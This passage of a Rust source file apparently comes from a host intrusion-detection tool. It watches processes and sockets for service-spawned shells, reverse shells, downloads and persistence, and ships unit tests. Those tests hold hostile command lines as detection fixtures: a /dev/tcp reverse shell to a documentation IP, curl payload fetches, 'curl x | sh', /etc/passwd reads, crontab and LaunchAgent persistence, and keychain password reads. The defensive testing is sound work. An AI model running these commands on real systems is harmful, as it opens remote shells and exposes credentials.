            .map(|d| d.flatten().filter_map(|e| std::fs::read_link(e.path()).ok()?.to_str()?.strip_prefix("socket:[")?.strip_suffix(']')?.parse().ok()).collect())
            .unwrap_or_default();
        if inodes.is_empty() {
            return Vec::new();
        }
        ["/proc/net/tcp", "/proc/net/tcp6"]
            .iter()
            .flat_map(|f| parse_proc_net_tcp(&std::fs::read_to_string(f).unwrap_or_default()))
            .filter(|r| inodes.contains(&r.4))
            .filter_map(|r| r.2)
            .collect()
    }
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    {
        let _ = pid;
        Vec::new()
    }
}

/// One process read straight from the OS (macOS: libproc and KERN_PROCARGS2; Linux: /proc),
/// tens of microseconds instead of sysinfo's full-table refresh. `None` when it's gone or
/// can't be read (another user's process on macOS), in which case sysinfo is tried.
fn read_proc(pid: u32) -> Option<ProcLite> {
    #[cfg(target_os = "macos")]
    {
        let mut info: libc::proc_bsdinfo = unsafe { std::mem::zeroed() };
        let size = std::mem::size_of::<libc::proc_bsdinfo>() as i32;
        let n = unsafe { libc::proc_pidinfo(pid as i32, libc::PROC_PIDTBSDINFO, 0, (&mut info as *mut libc::proc_bsdinfo).cast(), size) };
        if n != size {
            return None;
        }
        let cstr = |b: &[libc::c_char]| {
            let bytes: Vec<u8> = b.iter().take_while(|c| **c != 0).map(|c| *c as u8).collect();
            String::from_utf8_lossy(&bytes).into_owned()
        };
        let mut path = vec![0u8; libc::PROC_PIDPATHINFO_MAXSIZE as usize];
        let len = unsafe { libc::proc_pidpath(pid as i32, path.as_mut_ptr().cast(), path.len() as u32) };
        let exe = (len > 0).then(|| String::from_utf8_lossy(&path[..len as usize]).into_owned());
        // KERN_PROCARGS2: argc (i32), the exec path, padding NULs, then argc arguments.
        let mut mib = [libc::CTL_KERN, libc::KERN_PROCARGS2, pid as i32];
        let mut buf = vec![0u8; 64 * 1024];
        let mut size = buf.len();
        let cmd = if unsafe { libc::sysctl(mib.as_mut_ptr(), 3, buf.as_mut_ptr().cast(), &mut size, std::ptr::null_mut(), 0) } == 0 && size > 4 {
            let argc = i32::from_ne_bytes([buf[0], buf[1], buf[2], buf[3]]).max(0) as usize;
            let rest = &buf[4..size];
            let after_path = rest.iter().position(|b| *b == 0).unwrap_or(rest.len());
            let args_start = rest[after_path..].iter().position(|b| *b != 0).map(|i| after_path + i).unwrap_or(rest.len());
            rest[args_start..].split(|b| *b == 0).take(argc).map(|a| String::from_utf8_lossy(a).into_owned()).collect::<Vec<_>>().join(" ")
        } else {
            String::new()
        };
        let name = {
            let long = cstr(&info.pbi_name);
            if long.is_empty() { cstr(&info.pbi_comm) } else { long }
        };
        Some(ProcLite { pid, ppid: Some(info.pbi_ppid).filter(|p| *p != 0), name, exe, cmd, uid: Some(info.pbi_uid), exe_changed_ms: None, stdio_socket: false })
    }
    #[cfg(target_os = "linux")]
    {
        let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
        let (open, close) = (stat.find('(')?, stat.rfind(')')?);
        let comm = stat[open + 1..close].to_string();
        let ppid = stat[close + 1..].split_whitespace().nth(1)?.parse::<u32>().ok().filter(|p| *p != 0);
        let cmd = std::fs::read(format!("/proc/{pid}/cmdline")).map(|b| b.split(|c| *c == 0).filter(|a| !a.is_empty()).map(|a| String::from_utf8_lossy(a).into_owned()).collect::<Vec<_>>().join(" ")).unwrap_or_default();
        let exe = std::fs::read_link(format!("/proc/{pid}/exe")).ok().map(|p| p.to_string_lossy().trim_end_matches(" (deleted)").to_string());
        let uid = std::fs::read_to_string(format!("/proc/{pid}/status")).ok().and_then(|s| s.lines().find_map(|l| l.strip_prefix("Uid:")).and_then(|v| v.split_whitespace().next()?.parse().ok()));
        // comm is cut at 15 characters; the executable's name is the full one.
        let name = match &exe {
            Some(e) if comm.len() >= 15 => e.rsplit('/').next().unwrap_or(&comm).to_string(),
            _ => comm,
        };
        Some(ProcLite { pid, ppid, name, exe, cmd, uid, exe_changed_ms: None, stdio_socket: false })
    }
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    {
        let _ = pid;
        None
    }
}

fn exe_changed_ms(exe: &str) -> Option<u64> {
    let m = std::fs::metadata(exe).ok()?;
    m.created().ok().max(m.modified().ok())?.duration_since(UNIX_EPOCH).ok().map(|d| d.as_millis() as u64)
}

/// New and young processes: read directly where possible, sysinfo for the rest. `known` gives the
/// file stamp already looked up for an unchanged executable.
fn read_many(sys: &mut sysinfo::System, pids: &[u32], known: &HashMap<u32, ProcLite>) -> Vec<ProcLite> {
    let mut out = Vec::with_capacity(pids.len());
    let mut fallback = Vec::new();
    for &pid in pids {
        match read_proc(pid) {
            Some(mut p) => {
                p.exe_changed_ms = match known.get(&pid) {
                    Some(old) if old.exe == p.exe => old.exe_changed_ms,
                    _ => p.exe.as_deref().and_then(exe_changed_ms),
                };
                p.stdio_socket = is_shell(&p.name) && stdio_is_inet_socket(pid);
                out.push(p);
            }
            None => fallback.push(pid),
        }
    }
    // Windows has no direct reader here; on macOS and Linux a miss means the process is gone.
    if !fallback.is_empty() && cfg!(not(any(target_os = "macos", target_os = "linux"))) {
        out.extend(details(sys, &fallback));
    }
    out
}

fn details(sys: &mut sysinfo::System, pids: &[u32]) -> Vec<ProcLite> {
    use sysinfo::{Pid, ProcessRefreshKind, ProcessesToUpdate, UpdateKind};
    let list: Vec<Pid> = pids.iter().map(|p| Pid::from_u32(*p)).collect();
    sys.refresh_processes_specifics(ProcessesToUpdate::Some(&list), true, ProcessRefreshKind::new().with_exe(UpdateKind::Always).with_cmd(UpdateKind::Always).with_user(UpdateKind::OnlyIfNotSet));
    list.iter()
        .filter_map(|pid| sys.process(*pid))
        .filter(|p| p.thread_kind().is_none())
        .map(|p| {
            let exe = p.exe().map(|e| e.to_string_lossy().to_string());
            let exe_changed_ms = p.exe().and_then(|e| std::fs::metadata(e).ok()).and_then(|m| {
                let created = m.created().ok();
                let modified = m.modified().ok();
                created.max(modified)?.duration_since(UNIX_EPOCH).ok().map(|d| d.as_millis() as u64)
            });
            let name = p.name().to_string_lossy().to_string();
            ProcLite {
                pid: p.pid().as_u32(),
                ppid: p.parent().map(|pp| pp.as_u32()),
                stdio_socket: is_shell(&name) && stdio_is_inet_socket(p.pid().as_u32()),
                name,
                exe,
                cmd: p.cmd().iter().map(|a| a.to_string_lossy()).collect::<Vec<_>>().join(" "),
                uid: crate::processes::uid_of(p),
                exe_changed_ms,
            }
        })
        .collect()
}

struct Shared {
    tracker: Tracker,
    stats: WatchStats,
    services: ServiceSet,
    error: Option<String>,
}

/// The background watcher. Starts on creation and stops when dropped.
pub struct LiveWatch {
    shared: Arc<Mutex<Shared>>,
    stop: Arc<AtomicBool>,
    threads: Vec<JoinHandle<()>>,
}

/// How often the process list is read.
pub const INTERVAL: Duration = if cfg!(target_os = "windows") { Duration::from_millis(250) } else { Duration::from_millis(50) };
/// A new process is re-read this long, to see it exec after forking.
const YOUNG: Duration = Duration::from_millis(1500);

pub fn supported() -> bool {
    matches!(std::env::consts::OS, "macos" | "linux" | "windows")
}

impl LiveWatch {
    /// Starts watching. Programs this app starts itself (its probes) are ignored.
    pub fn start() -> Self {
        Self::start_ignoring(std::process::id())
    }

    /// `ignore` is a process whose descendants aren't judged (0: none).
    pub fn start_ignoring(ignore: u32) -> Self {
        let shared = Arc::new(Mutex::new(Shared {
            tracker: Tracker::new(Ctx::current(), ignore),
            stats: WatchStats { started_at_ms: now_ms(), interval_ms: INTERVAL.as_millis() as u64, ..Default::default() },
            services: ServiceSet::default(),
            error: None,
        }));
        let stop = Arc::new(AtomicBool::new(false));
        if !supported() {
            return Self { shared, stop, threads: vec![] };
        }
        // Sockets: which processes are services, and connections out from open chains.
        let sockets = {
            let (shared, stop) = (shared.clone(), stop.clone());
            std::thread::Builder::new()
                .name("live-watch-sockets".into())
                .spawn(move || {
                    let mut last_services = Instant::now() - Duration::from_secs(60);
                    while !stop.load(Ordering::Acquire) {
                        let now = now_ms();
                        let active = shared.lock().unwrap_or_else(|p| p.into_inner()).tracker.active_members(now);
                        if !active.is_empty() || last_services.elapsed() >= Duration::from_secs(10) {
                            match read_sockets() {
                                Ok(rows) => {
                                    let mut s = shared.lock().unwrap_or_else(|p| p.into_inner());
                                    if last_services.elapsed() >= Duration::from_secs(10) {
                                        s.services.0 = rows.iter().filter(|r| r.listening && !r.local_ip.is_loopback()).filter_map(|r| r.pid).collect();
                                        s.stats.services = s.services.0.len();
                                        last_services = Instant::now();
                                    }
                                    for r in &rows {
                                        if let (Some(pid), Some((ip, port))) = (r.pid, r.remote) {
                                            if active.contains(&pid) {
                                                s.tracker.observe_connection(pid, ip, port, now);
                                            }
                                        }
                                    }
                                    s.stats.last_socket_read_ms = Some(now);
                                }
                                Err(e) => shared.lock().unwrap_or_else(|p| p.into_inner()).error = Some(format!("Couldn't read connections: {e}")),
                            }
                        }
                        std::thread::sleep(if active.is_empty() { Duration::from_secs(2) } else { Duration::from_secs(1) });
                    }
                })
                .ok()
        };

        // Processes, about ten times a second.
        let processes = {
            let (shared, stop) = (shared.clone(), stop.clone());
            std::thread::Builder::new()
                .name("live-watch-processes".into())
                .spawn(move || {
                    let mut sys = sysinfo::System::new();
                    let mut known: HashSet<u32> = HashSet::new();
                    let mut young: HashMap<u32, Instant> = HashMap::new();
                    // Baseline: what's already running is recorded, and clear-cut chains raised.
                    let first = list_pids(&mut sys);
                    let existing = read_many(&mut sys, &first, &HashMap::new());
                    {
                        let mut s = shared.lock().unwrap_or_else(|p| p.into_inner());
                        for p in existing {
                            known.insert(p.pid);
                            s.tracker.add_existing(p);
                        }
                        known.extend(first.iter().copied());
                    }
                    // Give the socket thread a moment to learn the services first.
                    std::thread::sleep(Duration::from_millis(600));
                    {
                        let mut s = shared.lock().unwrap_or_else(|p| p.into_inner());
                        let Shared { tracker, services, .. } = &mut *s;
                        tracker.check_existing(services, now_ms());
                    }
                    let mut total_us: u128 = 0;
                    while !stop.load(Ordering::Acquire) {
                        let started = Instant::now();
                        let pids = list_pids(&mut sys);
                        let now_set: HashSet<u32> = pids.iter().copied().collect();
                        let new: Vec<u32> = pids.iter().copied().filter(|p| !known.contains(p)).collect();
                        let gone: Vec<u32> = known.iter().copied().filter(|p| !now_set.contains(p)).collect();
                        young.retain(|pid, at| at.elapsed() < YOUNG && now_set.contains(pid));
                        for pid in &new {
                            young.insert(*pid, Instant::now());
                        }
                        let to_read: Vec<u32> = young.keys().copied().collect();
                        let fresh = if to_read.is_empty() {
                            Vec::new()
                        } else {
                            let s = shared.lock().unwrap_or_else(|p| p.into_inner());
                            let known_procs: HashMap<u32, ProcLite> = to_read.iter().filter_map(|p| s.tracker.procs.get(p).map(|x| (*p, x.clone()))).collect();
                            drop(s);
                            read_many(&mut sys, &to_read, &known_procs)
                        };
                        {
                            let mut s = shared.lock().unwrap_or_else(|p| p.into_inner());
                            let now = now_ms();
                            for pid in &gone {
                                s.tracker.remove(*pid);
                                known.remove(pid);
                            }
                            let Shared { tracker, services, stats, .. } = &mut *s;
                            for p in fresh {
                                let changed = tracker.procs.get(&p.pid).is_none_or(|old| old.cmd != p.cmd || old.name != p.name);
                                if changed {
                                    stats.processes_checked += u64::from(!known.contains(&p.pid));
                                    known.insert(p.pid);
                                    tracker.observe(p, services, now);
                                }
                            }
                            known.extend(new.iter().copied());
                            // Processes in an open incident: their connections, every pass, so a
                            // download or call home that lasts a moment is still seen.
                            let members = tracker.active_members(now);
                            for pid in members.into_iter().take(64) {
                                for (ip, port) in connections_of(pid) {
                                    tracker.observe_connection(pid, ip, port, now);
                                }
                            }
                            let us = started.elapsed().as_micros();
                            total_us += us;
                            stats.ticks += 1;
                            stats.avg_tick_us = (total_us / u128::from(stats.ticks)) as u64;
                            stats.max_tick_us = stats.max_tick_us.max(us as u64);
                        }
                        std::thread::sleep(INTERVAL.saturating_sub(started.elapsed()));
                    }
                })
                .ok()
        };
        Self { shared, stop, threads: [sockets, processes].into_iter().flatten().collect() }
    }

    pub fn report(&self) -> LiveReport {
        let s = self.shared.lock().unwrap_or_else(|p| p.into_inner());
        LiveReport { supported: supported(), running: !self.threads.is_empty(), stats: s.stats.clone(), incidents: s.tracker.incidents(), error: s.error.clone() }
    }
}

impl Drop for LiveWatch {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Release);
        for t in self.threads.drain(..) {
            let _ = t.join();
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Svc(Vec<u32>);
    impl Services for Svc {
        fn is_service(&self, p: &ProcLite) -> bool {
            self.0.contains(&p.pid) || is_server_process(p)
        }
    }

    fn p(pid: u32, ppid: u32, name: &str, cmd: &str) -> ProcLite {
        ProcLite { pid, ppid: Some(ppid), name: name.into(), exe: Some(format!("/usr/bin/{name}")), cmd: cmd.into(), uid: Some(501), exe_changed_ms: None, stdio_socket: false }
    }

    fn tracker() -> Tracker {
        let mut t = Tracker::new(Ctx { os: "linux", home: Some("/home/me".into()) }, 99_999);
        t.add_existing(p(1, 0, "systemd", "/sbin/init"));
        t.add_existing(p(500, 1, "node", "node server.js"));
        t.add_existing(p(600, 1, "nginx", "nginx: worker process"));
        t.add_existing(p(700, 1, "sshd", "sshd: me@pts/0"));
        t.add_existing(p(701, 700, "bash", "-bash"));
        t
    }

    const T: u64 = 1_764_000_000_000;

    #[test]
    fn shell_from_a_listening_service_opens_an_incident_and_gathers_the_chain() {
        let mut t = tracker();
        let svc = Svc(vec![500]);
        // node (listening on 0.0.0.0) runs sh -c 'id; curl …'
        assert!(t.observe(p(800, 500, "sh", "sh -c id"), &svc, T));
        let i = &t.incidents()[0];
        assert_eq!(i.title, "node started sh");
        assert_eq!(i.severity, Severity::Medium);
        assert_eq!(i.origin.name, "node");
        assert_eq!(i.steps[0].flags[0].code, "shell-from-network-service");

        // Its children and the service's next shells join; recon and download are classified.
        assert!(t.observe(p(801, 800, "id", "id"), &svc, T + 50));
        assert!(t.observe(p(802, 500, "sh", "sh -c curl http://203.0.113.9/x -o /tmp/x"), &svc, T + 900));
        assert!(t.observe(p(803, 802, "curl", "curl http://203.0.113.9/x -o /tmp/x"), &svc, T + 950));
        // It connects out: that makes it high.
        assert!(t.observe_connection(803, "203.0.113.9".parse().unwrap(), 80, T + 1000));
        assert!(!t.observe_connection(803, "203.0.113.9".parse().unwrap(), 80, T + 3000), "same connection once");
        assert!(!t.observe_connection(803, "192.168.1.1".parse().unwrap(), 80, T + 3000), "LAN isn't the internet");

        let i = &t.incidents()[0];
        assert_eq!(t.incidents().len(), 1);
        let kinds: Vec<StepKind> = i.steps.iter().map(|s| s.kind.clone()).collect();
        assert_eq!(kinds, vec![StepKind::Trigger, StepKind::Recon, StepKind::Exec, StepKind::Download, StepKind::Connect]);
        assert_eq!(i.severity, Severity::High);
    }

    #[test]
    fn interactive_sessions_and_unrelated_shells_are_left_alone() {
        let mut t = tracker();
        let svc = Svc(vec![500]);
        assert!(!t.observe(p(900, 701, "curl", "curl -O https://example.com/file.zip"), &svc, T), "ssh session");
        // A terminal under a service-launched editor: the launcher stops the walk.
        t.add_existing(p(910, 500, "code", "code ."));
        assert!(!t.observe(p(911, 910, "zsh", "zsh"), &svc, T));
        assert!(t.incidents().is_empty());
    }

    #[test]
    fn servers_renamed_in_their_command_line_count_too() {
        let mut t = tracker();
        t.add_existing(p(610, 1, "bash", "/srv/bin/nginx -g daemon off;"));
        t.add_existing(p(611, 1, "postgres", "postgres: writer process"));
        assert!(t.observe(p(612, 610, "sh", "sh -c id"), &Svc(vec![]), T));
        assert_eq!(t.incidents()[0].origin.pid, 610);
    }

    #[test]
    fn known_server_names_count_when_their_socket_cant_be_seen() {
        let mut t = tracker();
        assert!(t.observe(p(820, 600, "sh", "sh -c 'cat /etc/passwd'"), &Svc(vec![]), T));
        assert_eq!(t.incidents()[0].origin.name, "nginx");
    }

    #[test]
    fn reverse_shell_is_high_on_its_own_and_exec_after_fork_updates_the_step() {
        let mut t = tracker();
        let svc = Svc(vec![]);
        // A fork of bash appears first with bash's command line…
        assert!(!t.observe(p(830, 701, "bash", "-bash"), &svc, T));
        // …then execs into the reverse shell a moment later.
        assert!(t.observe(p(830, 701, "bash", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"), &svc, T + 100));
        let i = &t.incidents()[0];
        assert_eq!(i.severity, Severity::High);
        assert!(i.title.starts_with("Reverse shell"));
        assert_eq!(i.steps.len(), 1);
    }

    #[test]
    fn document_app_ancestors_and_fresh_downloads() {
        let mut t = tracker();
        let svc = Svc(vec![]);
        t.add_existing(p(40, 1, "Microsoft Word", "/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word"));
        t.add_existing(p(41, 40, "osascript", "osascript -e x"));
        // Word → osascript → sh: found through the grandparent.
        assert!(t.observe(p(42, 41, "sh", "sh -c whoami"), &svc, T));
        assert!(t.incidents()[0].steps[0].flags.iter().any(|f| f.code == "shell-from-document-app"));

        let mut fresh = p(60, 701, "update", "/tmp/update --quiet");
        fresh.exe = Some("/tmp/update".into());
        fresh.exe_changed_ms = Some(T - 60_000);
        let flags = judge(&fresh, &[t.procs.get(&701).unwrap()], &svc, T, &Ctx { os: "linux", home: None });
        let f = flags.iter().find(|f| f.code == "fresh-download-run").unwrap();
        assert_eq!(f.severity, Severity::Medium, "started from an ssh shell, not a service");
    }

    #[test]
    fn a_shell_wired_to_a_socket_is_a_reverse_shell_whatever_its_command_line() {
        let mut t = tracker();
        let mut sh = p(840, 701, "bash", "bash -i");
        sh.stdio_socket = true;
        assert!(t.observe(sh, &Svc(vec![]), T));
        let i = &t.incidents()[0];
        assert_eq!(i.severity, Severity::High);
        assert!(i.title.starts_with("Reverse shell"), "{}", i.title);
    }

    #[test]
    fn keychain_reads_only_count_inside_a_chain() {
        let mut t = tracker();
        let svc = Svc(vec![500]);
        let gh = "security find-generic-password -s gh:github.com -wa me";
        assert!(!t.observe(p(850, 701, "security", gh), &svc, T), "gh reading its token");
        assert!(t.observe(p(851, 500, "sh", "sh -c x"), &svc, T + 10));
        assert!(t.observe(p(852, 851, "security", "security find-generic-password -s chrome"), &svc, T + 20));
        let step = &t.incidents()[0].steps[1];
        assert!(step.flags.iter().any(|f| f.code == "keychain-access"));
    }

    #[test]
    fn step_kinds_from_command_lines() {
        assert_eq!(step_kind("sudo", "sudo -n true"), StepKind::Escalate);
        assert_eq!(step_kind("sh", "sh -c 'echo x >> ~/.bashrc'"), StepKind::Persist);
        assert_eq!(step_kind("crontab", "crontab /tmp/c"), StepKind::Persist);
        assert_eq!(step_kind("cp", "cp x ~/Library/LaunchAgents/com.x.plist"), StepKind::Persist);
        assert_eq!(step_kind("schtasks.exe", "schtasks /create /tn x /tr y"), StepKind::Persist);
        assert_eq!(step_kind("wget", "wget http://x"), StepKind::Download);
        assert_eq!(step_kind("powershell.exe", "powershell iwr http://x -outfile y; invoke-webrequest"), StepKind::Download);
        assert_eq!(step_kind("whoami", "whoami"), StepKind::Recon);
        assert_eq!(step_kind("ls", "ls -la"), StepKind::Exec);
    }

    #[test]
    fn parses_proc_net_tcp() {
        let text = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
           0: 00000000:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 4242 1 0 100 0 0 10 0\n\
           1: 0100007F:1F91 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 4343 1 0 100 0 0 10 0\n\
           2: 0F02000A:C350 0971000C:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 4444 1 0 100 0 0 10 0\n";
        let rows = parse_proc_net_tcp(text);
        assert_eq!(rows[0], ("0.0.0.0".parse().unwrap(), 8080, None, true, 4242));
        assert!(rows[1].0.is_loopback() && rows[1].3);
        assert_eq!(rows[2].2, Some(("12.0.113.9".parse().unwrap(), 443)));
        assert_eq!(rows[2].0.to_string(), "10.0.2.15");
        let v6 = "  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
           0: 00000000000000000000000000000000:0050 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 5555 1 0 100 0 0 10 0\n";
        assert_eq!(parse_proc_net_tcp(v6)[0], ("::".parse().unwrap(), 80, None, true, 5555));
    }

    #[test]
    fn only_known_probes_from_our_sibling_sampler_are_ours() {
        let mut t = Tracker::new(Ctx { os: "windows", home: None }, 4000);
        t.add_existing(p(4000, 100, "live_bridge.exe", "live_bridge.exe"));
        t.add_existing(p(4001, 100, "live_bridge.exe", "live_bridge.exe"));
        t.add_existing(p(4002, 200, "live_bridge.exe", "live_bridge.exe"));
        let arg = crate::powershell::probe_argument(include_str!("../scripts/dns-cache.ps1"));
        let cmd = format!("powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {arg}");
        assert!(t.is_mine(&p(4003, 4001, "powershell.exe", &cmd)));
        assert!(!t.is_mine(&p(4003, 4002, "powershell.exe", &cmd)));
        assert!(!t.is_mine(&p(4003, 4001, "powershell.exe", &format!("{cmd}x"))));
    }

    #[test]
    fn our_own_children_are_ignored_except_the_self_test() {
        let mut t = Tracker::new(Ctx { os: "linux", home: None }, 4000);
        t.add_existing(p(4000, 1, "encshield", "encshield"));
        assert!(!t.observe(p(4001, 4000, "sh", "sh -c 'curl x | sh'"), &Svc(vec![4000]), T));
        let test = p(4002, 4000, "sh", &format!("sh -c sleep 4; true # {SELF_TEST_MARKER}: bash -i >& /dev/tcp/127.0.0.1/9 0>&1"));
        assert!(t.observe(test, &Svc(vec![]), T));
        assert!(t.incidents()[0].title.starts_with("Reverse shell"));
    }

    #[cfg(unix)]
    #[test]
    fn self_test_is_caught_by_the_app_watch() {
        // Ignoring this (test) process as the app does: the marker must still get it judged.
        let watch = LiveWatch::start();
        wait_until_watching(&watch);
        let pid = self_test().unwrap();
        let started = Instant::now();
        while started.elapsed() < Duration::from_secs(3) {
            if watch.report().incidents.iter().any(|i| i.suspect.pid == pid) {
                return;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        panic!("self-test not caught");
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn reads_a_process_s_own_connections() {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = l.local_addr().unwrap().port();
        let _c = std::net::TcpStream::connect(("127.0.0.1", port)).unwrap();
        let conns = connections_of(std::process::id());
        assert!(conns.contains(&("127.0.0.1".parse().unwrap(), port)), "{conns:?}");
    }

    /// Waits for the baseline (every running process read once) to finish and checks to begin.
    fn wait_until_watching(watch: &LiveWatch) {
        let started = Instant::now();
        while watch.report().stats.ticks < 2 {
            assert!(started.elapsed() < Duration::from_secs(30), "the watcher never started");
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    /// A real (harmless) shell whose input is a TCP connection to this test, with an innocent
    /// command line: caught by its socket, not its text.
    #[cfg(unix)]
    #[test]
    fn live_watch_catches_a_shell_wired_to_a_socket() {
        use std::os::fd::OwnedFd;
        let watch = LiveWatch::start_ignoring(0);
        wait_until_watching(&watch);
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let stream = std::net::TcpStream::connect(listener.local_addr().unwrap()).unwrap();
        let _accepted = listener.accept().unwrap();
        let marker = format!("{}", 60000 + std::process::id() % 5000);
        let started = Instant::now();
        let mut child = std::process::Command::new("/bin/sh")
            .arg("-c")
            .arg(format!("sleep 0.6; true {marker}"))
            .stdin(std::process::Stdio::from(OwnedFd::from(stream)))
            .spawn()
            .unwrap();
        let mut caught = None;
        while started.elapsed() < Duration::from_secs(3) {
            if watch.report().incidents.iter().any(|i| i.suspect.cmd.contains(&marker) && i.steps[0].flags.iter().any(|f| f.code == "reverse-shell")) {
                caught = Some(started.elapsed());
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        let _ = child.wait();
        let r = watch.report();
        let latency = caught.unwrap_or_else(|| panic!("the socket-wired shell wasn't raised: {:?} {:?}", r.stats, r.incidents.iter().map(|i| (&i.title, &i.suspect.cmd)).collect::<Vec<_>>()));
        eprintln!("socket shell raised in {latency:?}");
        assert!(latency < Duration::from_millis(500), "took {latency:?}");
    }

    /// Spawns a harmless process whose command line looks like a reverse shell and measures how
    /// long the live watch takes to raise it.
    #[cfg(unix)]
    #[test]
    fn live_watch_raises_a_new_process_within_a_fraction_of_a_second() {
        // The test process isn't the app: watch its children too.
        let watch = LiveWatch::start_ignoring(0);
        wait_until_watching(&watch); // baseline
        let marker = format!("{}", 40000 + std::process::id() % 20000);
        let started = Instant::now();
        // `sh -c` runs only the sleep; the rest is a comment that looks like a reverse shell.
        let mut child = std::process::Command::new("/bin/sh")
            .arg("-c")
            .arg(format!("sleep 0.5; true # bash -i >& /dev/tcp/127.0.0.1/{marker} 0>&1"))
            .spawn()
            .unwrap();
        let mut caught = None;
        while started.elapsed() < Duration::from_secs(3) {
            if watch.report().incidents.iter().any(|i| i.suspect.cmd.contains(&marker)) {
                caught = Some(started.elapsed());
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        let _ = child.wait();
        let r = watch.report();
        let latency = caught.unwrap_or_else(|| panic!("the reverse-shell-looking process wasn't raised: {:?} {:?}", r.stats, r.incidents.iter().map(|i| (&i.title, &i.suspect.cmd)).collect::<Vec<_>>()));
        eprintln!("raised in {latency:?}; stats {:?}", watch.report().stats);
        assert!(latency < Duration::from_millis(500), "took {latency:?}");
    }
}
